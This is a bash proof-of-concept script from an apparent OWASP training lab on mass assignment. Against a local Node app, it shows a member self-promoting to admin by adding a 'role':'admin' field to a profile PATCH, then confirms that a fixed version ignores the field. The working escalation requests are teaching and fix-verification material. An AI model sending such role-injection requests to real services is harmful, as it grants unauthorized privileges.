#!/usr/bin/env bash
# ARES OWASP Lab 005 — Mass Assignment -> Privilege Escalation — PoC
# Observable side effect: member Mallory PATCHes {"role":"admin"} onto her own
# profile and then reads the admin-only dashboard. Fixed drops the role field.
# Scope: 127.0.0.1 only. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4005}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null "$BASE/api/admin/stats" -H 'Authorization: Bearer tok_mallory' && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares005_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares005_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }

echo "== [VULNERABLE] src/app.js =="
start src
echo "-- Before: Mallory hits the admin endpoint (should be denied):"
curl -s -w ' [HTTP %{http_code}]' "$BASE/api/admin/stats" -H 'Authorization: Bearer tok_mallory'; echo
echo "-- Attack: PATCH profile with an extra role field:"
curl -s -X PATCH "$BASE/api/profile" -H 'Authorization: Bearer tok_mallory' -H 'Content-Type: application/json' \
  -d '{"display_name":"Mallory","role":"admin"}'; echo
echo "-- After: Mallory hits the admin endpoint again:"
ATTACK=$(curl -s -w ' [HTTP %{http_code}]' "$BASE/api/admin/stats" -H 'Authorization: Bearer tok_mallory')
echo "   $ATTACK"
if echo "$ATTACK" | grep -q 'ADMIN DASHBOARD'; then
  echo ">>> PRIV-ESC CONFIRMED: member self-promoted to admin via mass assignment."
else
  echo ">>> not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js =="
start fixed
echo "-- Attack: same PATCH with role=admin:"
PATCHED=$(curl -s -X PATCH "$BASE/api/profile" -H 'Authorization: Bearer tok_mallory' -H 'Content-Type: application/json' \
  -d '{"display_name":"Mallory","role":"admin"}'); echo "   $PATCHED"
echo "-- Admin endpoint after the attempt:"
DEF=$(curl -s -w ' [HTTP %{http_code}]' "$BASE/api/admin/stats" -H 'Authorization: Bearer tok_mallory')
echo "   $DEF"
if echo "$PATCHED" | grep -q '"ignoredFields":\["role"\]' && echo "$DEF" | grep -q 'admins only'; then
  echo ">>> FIX VERIFIED: role field ignored; still role=member; admin denied (403)."
else
  echo ">>> FIX FAILED"; exit 1
fi
